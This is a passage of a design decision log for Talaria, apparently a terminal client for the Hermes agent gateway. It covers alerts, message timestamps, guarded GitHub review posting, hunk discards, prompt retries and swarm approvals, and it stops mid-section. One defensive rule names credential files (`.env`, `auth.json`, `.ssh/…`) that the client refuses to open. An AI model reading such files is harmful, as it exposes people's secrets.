**Revisit when** `session.list` or an event has the cost.

### One end of background work gives one alert

**Decision.** A process that ends is seen twice: in the list that Talaria reads every five seconds, and in the turn that Hermes starts
to report it. The alert for the process wins, because it says what happened.
[`ends.rs`](../../crates/talaria-core/src/background/ends.rs) holds the rules.

- **List first.** The process alerts, and the end of the turn that names it does not.
- **Turn first.** Its alert waits for the list. The process then alerts for both. If its end earns no alert, for example because
  `failed` is in no list, the waiting one goes out.
- **The turn asks something.** That always alerts.
- **An alert that the shared limit drops** was no alert, so the turn still gives one.

**What is news.** An end that is seen while the list is read, or one of the last minute after a gap. The first list of a session only
says what was over before. A process that the person or anyone else stopped is never news.

**The text** has the program and one plain word after it. A command line can hold keys, addresses and names, and a desktop notification
is readable for everybody who sees the screen.

**Known gap.** Hermes names the process in the turn, and the fleet doesn't see that text. Who leaves the session between the two can
get both alerts.

**Revisit when** Hermes sends the end of a process as an event.

### Silence needs a report that the window is in front

**Decision.** With `[notifications] when = "unfocused"` an alert is dropped only when the last thing that the terminal said is that its
window is in front. Without a report, alerts come. A person who hears one too many has lost nothing; one who hears none can wait for hours.

- **After Ctrl+Z, an editor or a stop** the last report no longer counts. An editor can have its own window, and nothing was
  reported meanwhile.
- **A dropped alert leaves the shared limit alone**, so it can't hold back the next one.
- **The reports are on only with the setting.** They end before another program has the terminal, at the end and in the panic hook, so no
  `[I` reaches a shell. A process that is killed with signal 9 can't clean up; this holds for every mode.

**The risk stays with the person** and is in the description of the setting: a window can be in front of an empty chair.

### A message shows a time that is true, or none

Hermes stores a time with each message and sends none with a live event. Talaria dropped the stored one, and a stored time of the wrong
type kept the whole session from opening.

**Decision.** The transcript view shows a time beside each prompt and each reply. Which one depends on where Talaria knows it from:

| When | A prompt | A reply |
| --- | --- | --- |
| Live | When it was sent. If it waited behind a turn, when its own turn began. | When its first words arrived. |
| After a gap, a rewind, or a switch to another session and back | The same as before. | The same as before. |
| After an opening | What Hermes stored: the beginning of the turn. | What Hermes stored: the end of the reply. |

1. **A live time stays while this Talaria runs.** When a session is read again, each stored message is paired with the one that was shown:
   first by the stored time that is known already, then by the text and the nearest time, then by the place in a turn of which the other
   half is known. A pair keeps the live time. A message without a partner shows what Hermes stored.
2. **None instead of a wrong one.** A message has no time if Hermes stored none, if the stored one is not a number, not after 1970, after
   2100 or more than an hour ahead of this computer, if its event was replayed after a gap, or if the reply was already running when the
   session was opened. The time of the opening is never used.
3. **One bad row costs its own time only.** The generated type reads a time of the wrong type as absent
   (`LENIENT_TIME_STRUCTS` in the generator).
4. **The core has no clock.** The application gives it the time of arrival with each event, and it serves for that event only
   ([`times.rs`](../../crates/talaria-core/src/session/times.rs)). The times are kept beside the messages and not in them, so nothing that
   copies, exports, searches or prints a message can pick one up.
5. **The time is painted over the row and is not part of the text.** At 75 columns and more the text gets seven columns less. Below that
   the time stands in the row of the name, which has the room, so no text is laid out in fewer columns
   ([`times.rs`](../../crates/talaria-tui/src/pager/times.rs) of the pager).
6. **The zone is read from the system's own files**, each time the view opens ([`local_zone.rs`](../../crates/talaria-app/src/local_zone.rs)).
   If it can't be read, no times are shown: a time in UTC would look like a local one.

**Measured.** 4,000 stored messages, 400 keys and frames, an unoptimised build on a busy machine, medians of two rounds. A key took 0.49 and
0.56 ms at 60 columns before and 0.63 and 0.64 ms with times; at 120 columns 0.58 and 0.73 before, 0.54 and 0.56 with times. The frame after it
took 1.28 and 1.37 ms before and 1.46 and 1.49 with times at 60 columns, 1.76 and 2.09 before and 2.11 and 2.25 at 120. The `pager` benchmark
has a row for it.

**Rejected.** The time of the last word for a live reply, so that it is the same after an opening: it would change while the reply is
written, and stand still at a wrong value when the link is lost. The time of arrival for what is replayed after a gap: it can be many
minutes late. A crate for time zones: the rules that are needed are small, and the files are there.

**Known limits.** A reply that began during a gap has no time until the session is opened anew. A look at another session from the fleet
view shows no times.

**Revisit when.** Hermes sends a time with its live events, or stores when a reply began.

### Nothing is posted at GitHub without a typed yes, and a run is posted once

**Decision.** `talaria workflow post-review` puts the findings of a review on its pull request as one review of the kind `COMMENT`
([`post.rs`](../../crates/talaria-app/src/review/post.rs)). It shows the pull request, the account and the text, and asks for the word
`yes` in a terminal. There is no option that skips the question, no key in the interface that posts, and no way for a workflow to post:
models wrote the text after they had read foreign code, and other people get it by mail.

**Which pull request.** The name of a branch is not enough, because a fork can have the same one. The reviewed commit has to be the newest
one of exactly one open pull request, in the repository of the folder that the run was started in; `GH_REPO` does not count. This is
asked again after the yes.

**Once.** The note `posted-review.json` in the folder of the run says that the request goes, and it is on the disk before that. After an
answer in the 400s it is taken back, since GitHub has refused. After every other end nobody knows, and Talaria does not send again: the
next call looks for the id of the run, the account and the commit in the reviews of the pull request.

**The words of models stand only in code.** GitHub calls people and links issues in ordinary text, and neither a backslash nor `&#64;`
stops that. In a code span or block it does not. So a text of a model goes nowhere else, and the marks around it are longer than any in
it. Hidden characters go first, then what looks like a key, then paths outside the repository.

**Rejected.** `--yes`; posting after a review by itself; escaping each character, which is hard to read in the preview; `gh pr review`,
which has no comments at lines.

**Revisit when.** People want to choose single findings, or to edit the text before it goes.

### A hunk is discarded only when every other byte of the file stays

**Decision.** A discard of a hunk writes into the file itself, from the first byte that differs, after the file was compared with what the
person saw. It is refused, with the reason, when

- the file or the index differs from what was read, also when that happened while the question was open;
- the bytes in the folder are not the bytes in Git: a filter, an encoding or `autocrlf` stands between them;
- the file has a second name, is a link, or is reached through one.

`git checkout -p` does all of these, and writes the whole file anew. There it takes other line ends, another mode and a broken hard
link along. A discard cannot be taken back, so a doubt means: do nothing.

**What is left.** Between the last comparison and the first byte written nothing else runs, but a program that writes the file in that
moment is not seen. So the bytes from before are kept in the folder of Git while the file is written, and their place is named when
the file is not what it should be afterwards.

**The question takes no key in its first quarter of a second,** and a second X counts only when some time has passed since the key
before it. A terminal sends a held key as many presses, so without this a held X asked and answered. This holds for whole files too.

**Revisit when.** Talaria gets an undo for a discard.

### A hunk is one of two diffs, and it is told apart by everything that was read

**Decision.** The diff of a file with uncommitted changes is read as two: `HEAD` to index, and index to file
([`hunks.rs`](../../crates/talaria-app/src/review/hunks.rs)). A key acts on "hunk number n of this side" together with both diffs as the
person saw them. Before anything changes, both are read again, and any difference means: do nothing, say so, show the new diff. The
names of the contents are in the diffs (`--full-index`), so equal diffs mean equal contents.

**The new content is made in memory.** Nothing goes through `git apply`. All hunks of a side have to give exactly the bytes that Git has;
otherwise no hunk is offered, and the whole file can still be staged. The bytes of the diff are never turned into text and back. The
new index entry is written into Git's own `index.lock`, which Talaria holds from before the comparison, and takes effect by a rename.

**Only a plain change of one regular file has hunks.** New, deleted, renamed, conflicted, binary and very long files, changed modes, links
and submodules have the actions of the whole file, with one sentence why.

**The list.** Space on a file that is staged in part stages the rest. It unstaged the file before, which threw the choice of hunks away
without a word. An action on all files says how many such choices it ended.

**Rejected.** One diff against `HEAD`: its hunks do not fit the index, and it cannot show both sides of one line. `git apply --cached`:
it looks for a hunk that has moved, and the person's configuration changes what it does.

**Revisit when.** Somebody wants to split a hunk or to choose single lines.

### `/changes` follows the folder that the session works in, inside the repositories of the launch folder

**Decision.** `/changes` opens the folder of the last `/cd`, and else the one that the session was opened with. A record of a worktree
counts only while the session works in that worktree. The repositories that may be reviewed are those of the launch folder: its checkout
and, when it is a linked worktree, the main checkout ([`locate.rs`](../../crates/talaria-app/src/review/locate.rs)).

**Why the main checkout as well.** `talaria -w` starts in a worktree, so the launch folder and its checkout were not in the list of
repositories, and nothing opened. Git has to name the two as each other's, so a `.git` file that points into a strange repository opens
nothing. A folder that Hermes reports and that is in none of them stays closed, and `/changes` says which folder that is.

**Rejected.** Trusting the folder that Hermes reports; it can be any folder, and Git runs what a repository's configuration names.

**Revisit when.** A session can work in several repositories at once.

### An instruction file opens without a question only when three sides agree

**Decision.** `/instructions` opens a file at once only if Hermes named it for this session, its own name is one that Hermes gives to
instruction files, and the disk shows a regular file, no link, in the project or directly in the folder of this Hermes profile
([`instructions.rs`](../../crates/talaria-app/src/instructions.rs)). For everything else a question shows the whole path, for a link the
path it leads to. A key file (`.env`, `auth.json`, `.ssh/…` and the others that Hermes keeps from its own tools) never opens, by its
own name or behind a link.

- The path comes from a program that reads other people's repositories. `AGENTS.md` can be a link to anything.
- The project ends at the Git repository. If that holds the person's whole home, only the session's own folder counts.
- The file is looked at again just before the editor starts, and it must be the same one. It is the last argument of the editor,
  and no shell reads it.
- A yes counts only while the whole path fits on the screen.
- `AGENTS.md` is made by the editor, not by Talaria. A person who closes the editor without saving has no empty file.

**What a recording keeps.** The label and the state of each file. The path is taken out of the answer of `session.context_breakdown`
before it is recorded, and a frame with the question in it is withheld whole, as with approval rules. A stand-in in one part of a frame
would need a second drawing of each frame.

**Rejected.** An editor inside Talaria. Reading the file to show it: then its content would be on the screen and in a recording. Rows
for the files in the block of `/context`: that block is part of the conversation and has no selection.

**Revisit when** Hermes reads changed instruction files in a running session.

### A worktree with a pull request gets nothing that belongs to the person

**Decision.** `--base` names a branch of `origin` or a pull request, and nothing else
([`base.rs`](../../crates/talaria-app/src/worktree/base.rs)). Every way to write a pull request (`#7`, `pull/7/head`,
`refs/pull/7/head`, its address) becomes the same value, and a tree that starts there

- gets nothing from `.worktreeinclude`: no copies of keys and no links into the own checkout,
- is on a new `talaria/…` branch without an upstream, so a push can't go to the pull request by accident,
- is made without Git hooks: a `post-checkout` hook that installs packages would run what that code says, and one that links keys
  would bring them there,
- says that the code is somebody else's and that its instruction files steer the agent.

Any other text that begins with `refs/` is refused, so no second spelling gets round these rules. An address counts only when it is of
the repository of `origin`.

**Git's answer decides.** If `origin` answered and does not have the branch, the start fails, also when an old copy is here; the line
names the copy. The copy is used only when `origin` could not be reached. A pull request has no copy, so then it is refused. All of
this happens before a folder, a branch or a session is made.

**Rejected.** `gh pr checkout`: it needs a sign-in, and it sets the upstream. A question before the start: a script can't answer it, and
the person has just named the pull request. Fetching submodules: their addresses come from the code that was checked out.

**Revisit when** Hermes can start a session that reads no instruction files of its folder.

### A folder after `/cd` is completed only when it arrives unchanged

**Decision.** The list after `/cd` reads the disk on a thread of its own. A new letter replaces the look that waits, at most 50,000 names
or two seconds of a folder are read, and an answer counts only for the text it was asked for. Each name goes through the parser of
`/cd` before it is listed. One that would come back as something else (`-`, `~x`, a space at the end, a control character) is
left out. No row is marked by itself: Enter moves to what is typed, and a row that the arrow keys chose fills the line first.

- A network folder can hang for minutes, and a system call can't be stopped. So a hanging look keeps its thread, and at most a few
  threads can hang; typing never waits for one.
- A Tab that was pressed before the answer counts when it comes, but only for the same line.
- On a remote gateway nothing is read. This disk has other folders than that machine.

**Rejected.** Quotes or backslashes in the completed line: `/cd` takes the text as it is, so they would become part of the name. The
completion of Hermes (`complete.path`): it lists files too, and it answers for the folder of the gateway.

**Revisit when** Hermes completes folders for a session on another machine.

### A prompt that waits for Hermes is sent at most once, and its id decides it

A restart of Hermes takes 20 to 40 seconds. A prompt that was sent in that time came back as "Hermes refused the prompt
(not_connected)", although nobody had refused anything.

**Decision.** A prompt that Hermes can't take now waits, and is sent when its session is attached again.

1. **The submission id decides, not the text and not the clock.** A prompt gets its id once and keeps it. Hermes stores one admission for
   each id and answers a second request with the first one's receipt, so a prompt without a receipt is settled by sending the same request
   again. That is safe whether Hermes has it, has run it, or has never seen it. A row of the queue with that id settles it too.
2. **One rule for "never left" and "no receipt".** Both wait. The difference is only in what may come back: a text that may have run never
   goes into the input box, where Enter would send it under a new id. It goes into the prompt history, with a line that says so.
3. **It belongs to the session it was typed for.** The next one of a session leaves when Hermes has answered the one before, so the order
   holds. If the session can't be opened any more, the text goes back to the person.
4. **Two minutes for each prompt, then nothing is sent later.** A prompt that runs an hour later answers a question that nobody has any more.
5. **One time for the next look, and none while nothing waits.** It is the earliest of the deadlines and, while the connection is up, of the
   next try. `runtime_draining` with a connection that stays is tried every ten seconds.
6. **Commands are not repeated.** `/undo` or `/goal` can mean something else after a restart. The line goes back into the empty box.
   A command that Talaria runs itself and that needs Hermes does not even start while Hermes is away. So there is one place for all of
   them, and none can run and be in the box too.
7. **What comes back by itself stays together.** The next prompt goes below one that came back before it, while nobody has touched that.

The rules are in [`waiting.rs`](../../crates/talaria-core/src/queue/waiting.rs) of the core, without a clock and without a connection. What
the application does with them is in [its own `waiting.rs`](../../crates/talaria-app/src/app/waiting.rs).

**Rejected.** Look for the text in the conversation that Hermes sends after the restart: two prompts can say the same, and Hermes joins
prompts that waited together into one message. Keep the prompts over a restart of Talaria: what was typed for a conversation in front
would then be sent into one that nobody looks at. Say that Hermes lost a prompt when its receipt says `completed` and no message has
its text: the same is true of one that ran and was undone. The result in the receipt is certain, and
[decides it since](#a-prompt-that-hermes-took-comes-back-only-when-its-receipt-proves-that-nothing-ran).

**Known limit.** A prompt for a session of another profile leaves when that profile is in front again, because each connection has one
profile. If that takes more than two minutes, the text goes back to the person.

**Revisit when.** Hermes stores prompts for a client that is away, or changes what it answers to an id that it has.

### The reader of keys compares the size of the window itself

`crossterm` waits for keys and for the signal of a new size at once. When both were there, its usual reader returned with the first and
lost sight of the other: a new size stayed unseen, or a key waited for the next one.

**Decision.** Three things together.

1. The program is built with the library's other reader, the feature `use-dev-tty`. It asks again for what it has not read, so neither
   waits. It reads the same terminal, and brings in one small crate that the tests had already.
2. Each time the reader of keys wakes, it asks the system for the size, which is one call. If that is not the size it saw last, it sends the
   change itself. The library can report the same change a moment later. For one second as many of its reports are dropped as there were
   changes, so each is handled once, also when two come close together. This is for a change that brings no signal, such as one while a
   shell of its own job has the terminal. While an editor or a shell has it nothing is read, as before, and the first look afterwards finds
   the new size. A size that can't be read changes nothing.
3. The wait of 25 milliseconds is ours, on standard input. The library is asked only when something is there to read, for a few looks after
   each of its events, because it can hold more of them, and four times a second for a signal without a new size, with which a terminal asks
   to be drawn again. Left to wait itself, that reader goes round without sleeping for the last part of a millisecond of every wait,
   [which cost six times the processor time](LEARNINGS.md#2026-12-29--a-wait-that-is-cut-to-whole-milliseconds-does-not-sleep-at-its-end).

**Rejected.** A signal handler of our own: two in one program, and the key would still wait. The size at each frame: a change without a
frame would stay unseen, and an idle screen draws none.

**Revisit when.** The library's usual reader reads all that one wait reports. That is not so on its main branch today.

### An end is said when the list says it, and an archive sends two numbers

**Decision.** `/resume` and `/fleet` can end a session and archive a conversation. Both look at the session first
(`session.resume` without messages, on the side connection) and then ask one question that names what is lost. The rules are in
[`put_away.rs`](../../crates/talaria-core/src/put_away.rs) of the core, the calls in
[`put_away.rs`](../../crates/talaria-app/src/put_away.rs) of the application. The two views share them.

**An end** has a fixed order: remove the queued prompts that the question counted, look again, stop the turn with its generation, wait
until it rests, send `session.detach` with `end_reason: "user_exit"`, and read `session.list` and `session.active_list`. Each step
can end it with a sentence, and nothing is sent after that.

- Hermes answers `detached: true` to every end, also when it keeps the session. Only the lists know.
- A stop starts the next queued prompt, which costs tokens. With `hold_queue` the session never ends. So the prompts go first, and only
  those that the person was asked about.
- An end without a stop leaves an open question open for up to 90 seconds. Then the model is asked again.
- Hermes does not say why it keeps a session. Another client is the usual reason and not the only one, so the sentence says "may".

**An archive** sends `expected_revision` and `expected_generation`. A turn that begins changes only the second. With the first
alone, Hermes archives a session that works, and it goes on out of sight. After a conflict Talaria looks again. A session
that works or waits now is refused; any other gets one more try with the numbers that the conflict named. An answer that was
lost is never followed by a second request: `info.archived` says what happened.

**The archived conversations** come from `GET /api/sessions?archived=only`, because no form of `session.list` has a closed one. The
rows have the two numbers, so taking one back needs no look.

**Keys.** Shift+X and Shift+A, because the fleet has `x` for a stop and `a` for an answer, and a capital letter is not hit by accident.
In the search of `/resume` they are letters. The question takes a yes a quarter of a second after all of it is on the screen. The
question before a stop had no such pause, so two `x` in one go stopped a turn; it has the same one now.

**Rejected.** *Delete*: it can't be undone. *Asking without the look*: the question could not say what is lost. *The way of `rename`*,
which sends revision 0 and corrects itself with its one retry: a real conflict would have none left. *Showing "ended" for a session
that a person ended here*: they know it.

**Revisit when** Hermes says in its answer whether the session ended, or lists archived conversations over its socket.

### A folder goes without `--force` when all its files have landed

**Decision.** `worktrees prune`, and `worktrees remove` without `--force`, take a folder with uncommitted files when each of them is
byte for byte what a checkout of its landed commit gives, and the project's `HEAD` has that commit
([`landed.rs`](../../crates/talaria-workflow/src/worktree/git/landed.rs)). The preview names the commit. A worker of a swarm rarely
commits, so before this nearly every folder of a swarm needed `--force`, and people who type that every time lose something one day.

**The last look is Git's.** `git worktree remove --force` deletes what came a moment before; that was measured. So the folder is set
aside, looked at again, and its branch and index are put on the commit that has all its files. Then it is clean, and Git removes it
without `--force`, which looks once more. The index from before is kept beside it under a name with both commits. If anything has
changed, or after a kill, the next step puts the branch, the index and the folder back.

**Bytes, not `git status`.** With `text` attributes Git calls a file with other line endings unchanged. The bytes are compared
with what a checkout would write.

**A saved branch no longer keeps the folder by itself.** It does when it has anything that has not landed. One with exactly the
landed files says nothing new. The branch stays either way, and the output names it: saved work is only deleted by a person.

**Rejected.** A rule for work that a person took over with a rebase, a squash or a cherry-pick. `HEAD` then has other commits, and
"the same content somewhere in the history" is a guess about files that are gone afterwards.

**Revisit when.** People report folders that stay although everything in them has landed.

### A ref holds the newest joined commit of a swarm

**Decision.** The branch of a swarm belongs to the person, who may delete it while the swarm works. The newest joined commit now also
has a ref under `refs/talaria/swarm/<run>/`, like the commits of a failed check. A resume sets it for a run that an older version began.
So `git gc --prune=now` takes nothing that the next piece needs.

**What is left afterwards.** With the last folder of a run, these refs go, and so do the branches of its joined work if `HEAD` has
them, no folder has them checked out and nobody has moved them. In every other case they stay, with `--force` too, and the output
says why. Joined work that no branch has keeps its ref. Only `--force` lets go of it, and names the commit. So only `…-saved` branches
are left of a run whose work was merged.

## 2026-12-28

### An event about the approval mode is a reason to read it, and no answer

This changes the entry of 2026-10-24, [The approvals segment shows only values Hermes confirmed](#2026-10-24--the-approvals-segment-shows-only-values-hermes-confirmed),
whose "Revisit when" has come true for the profile's mode. Hermes v1.1.1 sends `session.info` with `approval_mode` to each
open session when the mode has changed, whoever changed it. For the bypass of a session it still sends nothing.

**Decision.** The segment still shows only what a read has confirmed. An event is a reason to read:

1. Only a mode that differs from the last one known is news. Hermes puts the mode into every `session.info` with the facts of a
   session, several in each turn, so the same mode asks for nothing. There is no timer.
2. News takes the confirmed mode away at once. Between the event and the answer the segment is empty.
3. An answer that was asked for before the news does not count, whether it is a value or an error. The mode is read once more, and never
   with two reads on their way. The same holds when the answer to an own change and the last event name different modes.
4. An own change is known by what this window asked for: with `/permissions`, `/approvals`, `/config` or `/configure`. The event and
   the answer come 0 to 12 ms apart in either order, so neither order may decide whose change it is.
5. A change to `off` from elsewhere gives one line. A read at the end of a turn can find it before the event does. If this gateway has
   never named a mode in an event, the line waits for the first one that does, so an older gateway stays silent as before.
6. A refusal that names `approvals.mode` puts the known mode in doubt too, and it is read once.
7. Lost events do the same. Hermes v1.1.1 numbers events that a window never gets, so the next event leaves a gap: the client drops it
   and asks for a snapshot, which does not name the mode. The event about the mode can be the one that is dropped.

The code is in [`permissions.rs`](../../crates/talaria-core/src/permissions.rs), and which event counts is in
[`approval_news.rs`](../../crates/talaria-app/src/app/approval_news.rs).

**Rejected.** Show the word of the event: it can be older than an answer that is already there, and a replay after a reconnect brings old
ones. Keep the old mode with a mark until the read is done: a mark that is seen for 10 ms teaches nobody anything, and the old mode is
the one thing that is certainly in doubt. A poll: it would ask for nothing nearly always.

**Known limit.** An administrator can pin the mode while Hermes runs. Hermes sends no event then, so the segment is wrong until the next
turn ends or somebody tries to change the mode.

**Revisit when.** Hermes sends an event for the bypass of a session or for a pinned mode.

### The cost of a turn is a difference that the token counts prove, or null

**Decision.** Version 3 of the [status command's document](../formats/status-line.md) has the five fields decided on
[2026-12-22](#version-2-of-the-status-command-input-including-cache-hit-counts), and also allowance, latency and the cost of the last
turn. That entry left these three out: the first two arrive without a request, and the cost needs one for each finished turn.

`estimated_cost_usd` in a receipt of Hermes v1.1.1 is no cost of a turn. It is the total since the agent was built
(`gateway/session_controls.py` takes it from the agent). Three turns of 0.106, 0.318 and 0.105 US dollars gave 0.106, 0.424 and 0.529. The
receipt's own `usage` counts the turn alone, but has no cost. So [`turn_cost.rs`](../../crates/talaria-core/src/session/turn_cost.rs)
takes one of two:

1. The tokens of the total are those of the turn: the agent is new, and the total is the turn's cost.
2. The tokens of the total read before, plus those of this turn, are those of the new total: nothing but this turn lies between
   them, and the difference is its cost.

Everything else is null. That covers a model change, `/compress`, a restart, a missed receipt and calls that Hermes makes between two
turns. The cost is also null with the status `unknown`, with a negative difference, for a turn that was stopped and for one without
counted tokens: for those last two Hermes has no complete count. `included` counts only with a difference of zero, because the status speaks of the last call alone.

| Figure | Counts | Null |
| --- | --- | --- |
| Cache reads and hit rate | since the agent was built | after a change of provider; the rate also while nothing was read |
| Context | the conversation as the model last saw it | before the first figure and after a compaction |
| Allowance | one window that Hermes chooses | none sent, another provider's, or started again |
| Latency | the mean of whole calls, the last ten at most | after a change of provider |
| Cost | one turn | unless one of the two rules above holds |

**Whose figures they are.** [`usage_owner.rs`](../../crates/talaria-core/src/session/usage_owner.rs) compares the provider in each reading
with the one in `session.info`. After a change of provider, and while another one answers in place of the session's own, allowance and
latency are dropped. This holds for the built-in line too, which showed the old plan until the next turn. Hermes calls every endpoint that
a person added `custom` in a reading, and by its name in `session.info`, so there the model decides. A snapshot of a session without a
loaded agent has the allowance of the signed-in Nous account, whatever its provider. It is taken for a session on Nous alone.

**The request.** `prompt.receipt` is asked for once after a turn, in a task of its own, only with a status command. No answer, a refusal
and an old gateway all leave the cost null, without a notice and without a second try. An answer counts only for its own turn and
session. When it is late, its total still serves the next difference.

**Rejected.** A total for the session: it would fall back to zero with each new agent. The price of a turn worked out from its tokens:
Talaria has no price list. Showing the total as it comes: it reads like the turn's cost, and is the wrong one from the second turn on. A
zero for an unknown cost. Counting a stopped turn by the same rule: Hermes does not count a stream that was cut off, so the
figure would be too low.

**Consequence.** The first turn after a resume or a reconnect often has no cost. A subagent that ends after its turn adds its cost to the
next one, because Hermes adds it to the total without tokens. Calls for a title or a summary are in no total of the agent, so they are
in no turn's cost. The page says both.

**Revisit when.** Hermes puts the cost of the turn into the receipt or into `message.complete`. Then the request can go.

### A key press looks at the theme file, and "default" is the one mark beside a badge

**Decision.** This replaces "File watching remains deferred" from the decision about theme files, and it adds one exception to
the rule that a row of the model picker has at most one badge.

1. After a key press Talaria looks whether the selected theme file is another version
   ([`watch.rs`](../../crates/talaria-app/src/theme_file/watch.rs)). It compares time, size, inode and change time for "different", not
   for "newer", so an older copy counts. The text decides at the end: the same text draws nothing.
2. A look has a thread of its own, one at a time. It is not in the queue of the `/theme` commands, and no key, command
   or `/quit` waits for it. Its result is dropped when the selection changed meanwhile.
3. A file that cannot be used is looked at again after 100 ms before anybody hears of it, because a program that saves can leave it empty or
   away for a moment. After that there is one notice for this version. `/theme reload` always answers.
4. The start waits at most two seconds for the theme files.
5. `default` in the model picker is a tag. It stands after the badge and is the first to give way; then the details say "New sessions start
   with this model." It stands only where a new session of this profile would take the saved model: the same check decides
   both, and the file with the choices is read again when the picker opens.

**Rationale.** A timer wakes an idle program, and a watcher needs another library for each system and says nothing on many network
disks. Somebody who edits a theme comes back with a key press anyway. A runtime waits for its workers at the end, so a look at a dead disk
on one of them would hold `/quit`; a thread of its own does not. A model can be the current one and the saved one at once, and with one
badge the more frequent case would hide the other.

**Consequence.** Each key press costs three `open` calls and one `fstat` while a theme file is selected, and nothing with a built-in theme. A file that was
written less than two seconds before it was read is read again at the next key, because some disks keep whole seconds. A
file with the name of a selected built-in theme needs `/theme reload`. The session picker counts sessions, and the shared frame
counts its rows with the headings, as before.

**Rejected.** The word "default" alone in details and notices: a profile can have that name.

**Revisit when.** People keep a theme file open beside Talaria and want to see it without a key press.

### One file decides whether a page may reach the Hermes on this computer

**Decision.** The dashboard routes and the control socket belong to the Hermes on this computer. Talaria has no such way to a
remote one. Everything the interface does over them goes through one pass, `LocalHermes` in
[`local_hermes.rs`](../../crates/talaria-app/src/local_hermes.rs):

1. A page asks `AppState::local_hermes` for the pass. It is open for `HostTarget::Local` and for nothing else, so a new kind of
   target is closed until somebody names it there. A shut pass finds no gateway, gives no ticket and sends nothing.
2. The target that the person chose decides, not the connection. The pass is also shut while Talaria connects to the remote and
   after it has lost it.
3. The pass is asked again for each ticket, and each request needs a new ticket. A change to a remote shuts every pass that was
   given out before, for good. A page, a retry or a save that comes late reaches nothing.
4. A test at the end of that file reads the sources of the interface. Code that builds such a client, takes such a ticket or asks
   the control socket anywhere else fails it, except for a short list with a count and a reason for each entry.
5. What a page says instead is in [`this_computer.rs`](../../crates/talaria-core/src/this_computer.rs): one sentence with the page,
   the remote by name, and a way that works.

`/capabilities`, `/mcp`, `/cron` and `/providers` keep the half that goes over the connection of the session. Their services get no
client for the other half, and the page says in its place why it is missing.

**Rationale.** Each page had found the gateway by itself, from the home folder of Hermes on this computer, and only a few asked for the
target first. A check in each page would have repaired the pages of today and not the next one. The connection is the wrong thing to
ask: while a remote is away the screen still shows its session, and a restart or a save would then have gone to this computer.

**Consequence.** An API key for a remote is saved without a check before it: the check is a dashboard route, so the key would go to
another computer. A skill from the hub is installed on a remote without Talaria's view of its scan. Hermes scans there all the same
and refuses what its rules forbid. Workflows run on this computer, and the view of a run reads its files; the live events of its
sessions, which it asked the gateway here for, are left out while a remote is chosen. A plugin on a remote is looked up and updated
over the connection, but its manifest can't be read there, so Talaria can't name what the new version may do beyond what Hermes asked
about. A text from the editor of the Learned tab that comes back while a remote is chosen goes to neither Hermes; the tab keeps it.

**Revisit** when the owner decides on [these pages for the remote itself](QUEUED.md#dashboard-pages-for-a-remote-hermes).

### An edit of a memory finds its own entry again, or none

**Decision.** The tab [Learned](../terminal-ui.md#what-hermes-has-learned) changes an entry only while it has the text that the
person saw, and offers an edited text only for the entry that it was written for. Six rules hold it:

1. A memory is named by the print of its text that Hermes v1.1.1 puts into its id (`memory:memory:0:d8f4d16ecaa3`). The place in the
   id means nothing. An id without a print can be read and not changed, because the place alone would soon name another entry.
2. Right before each write the entry is read again and compared, letter by letter, with the text that the person saw
   ([service](../../crates/talaria-app/src/memory/learned.rs)). Another text, or no entry, and nothing is sent.
3. When nothing was sent, the list is read again, with every memory in full, because the list cuts a memory at 1,200 characters and does not
   say so. The entry is then looked for ([`find.rs`](../../crates/talaria-core/src/memory/learned/find.rs)): its old print, the
   new text, and last a successor.
4. A successor must have taken the place of the old entry. Hermes replaces a memory where it stands and adds a new one at the end of the
   file. So an entry that nobody saw before, alone between the same two neighbours, is the old one with other words, if it also shares at
   least a third of the text with it. That is counted in letters, because small words stand in every text. At the end of the file the
   place proves nothing, so there it needs three quarters of the words both ways, or all the words of one of the two. Two that fit count
   as none. When other entries of the old list are gone too, the new one must have more words in common with the edited entry than with
   each of them.
5. When no entry fits, the text is kept and can be copied. There is no list to choose from: it would only have neighbours in it.
6. A write goes out once. After a lost answer the list says whether the text arrived. A third text there proves neither, and
   Talaria then says that it does not know.

**The text of the person** stays in memory until Hermes has it or the person throws it away, also when the page is closed or the
profile changes. It is in no file but the one of the editor. That one is in a private folder under `~/.talaria/editing`, which goes when the
editor ends or Talaria does ([`learned_editor.rs`](../../crates/talaria-app/src/learned_editor.rs)). When both cannot be had, the
removal wins: these texts are about the person.

**Rationale.** A background review can rewrite the list at any moment, and an editor can be open for an hour. An edit that lands on a
neighbour destroys a memory that nobody looked at, and nobody would notice it. A wrong "it is gone" costs one paste.

**Consequence.** An entry that was both moved and rewritten counts as gone. Each change is one more request. Hermes looks a memory up
by its print while it holds its lock, so there is no gap for memories. For a skill there is one, between the last read and the write: Hermes takes
its name alone.

**Rejected.** The most similar entry of the whole list: two memories about one subject are often more alike than two versions of one. The
same place in the list. Keeping an unsent text in a recovery file, as for other editors. Sending again after a lost answer.

**Revisit when.** Hermes takes the expected text or a revision with a write, or gives a memory an id that outlives its text.

### A model is added to a swarm beside its charter, and only by a person

**Decision.** A person can let one role of a working swarm use one more model. This replaces the part of [the decision about a
swarm without an open model](#a-swarm-without-an-open-model-asks-its-coordinator-first-then-the-person) that rejected it.

1. The approved charter is never changed, in its file, in the journal or in the first line of the board. An addition is an
   event of its own (`swarm_addition`), and the charter of now is the approved one with the additions applied in order.
2. The yes is a file in the folder of the run, like a raise. The rules take it at one place between two deliveries, and a
   resume applies it there again. Its id makes it count once, whoever reads it and however often.
3. The approval is a hash of the whole charter of now, the limits, the model, its price and the provider's limit of agents. So
   a raise makes an open question about a model old, and the other way round.
4. The model comes last in its step. It gets work only by the rules for several models, and no limit goes up.
5. One event does all that follows from it, in this order: the route is there, an open `no_route` question about that step is
   withdrawn, and a turn that waits in the queue of a closed provider is given back.

**Rationale.** The charter was fixed because it is what a person approved. That is kept: the person approves the addition in
the same way, and both stay readable. A changed charter file could not say which part was approved when. The queue has to be
told, because a role with one model has no turn that is given back: the piece would wait a minute, ask the closed provider
again and fail beside a model that is open.

**Consequence.** Catalogue, sign-in, price and effort are looked up twice, before the question and after the yes. Hermes calls
a provider signed out for a moment while it opens a session, so that is asked again before a refusal. The catalogue of Hermes
1.1 does not say whether a model takes tools; only a mark in the person's own configuration does, so only that is refused. At
the start the same two findings are a line in the question and refuse nothing.

**Rejected.** A yes that starts a runner when there is none: nothing else that a person leaves for a run does that. Letting
the coordinator ask for a model: its texts can come from what a worker read. A new step: the ladder decides when work moves
up, and that is another approval.

**Revisit when.** People want to take a model away again, or change the order.

### A tool filter is read before and after each save

**Decision.** `PUT /api/mcp/servers/{name}/tools` replaces the whole filter of a server, so Talaria never sends one that it only
remembers ([`tools.rs`](../../crates/talaria-core/src/mcp/tools.rs)). Five things hold it:

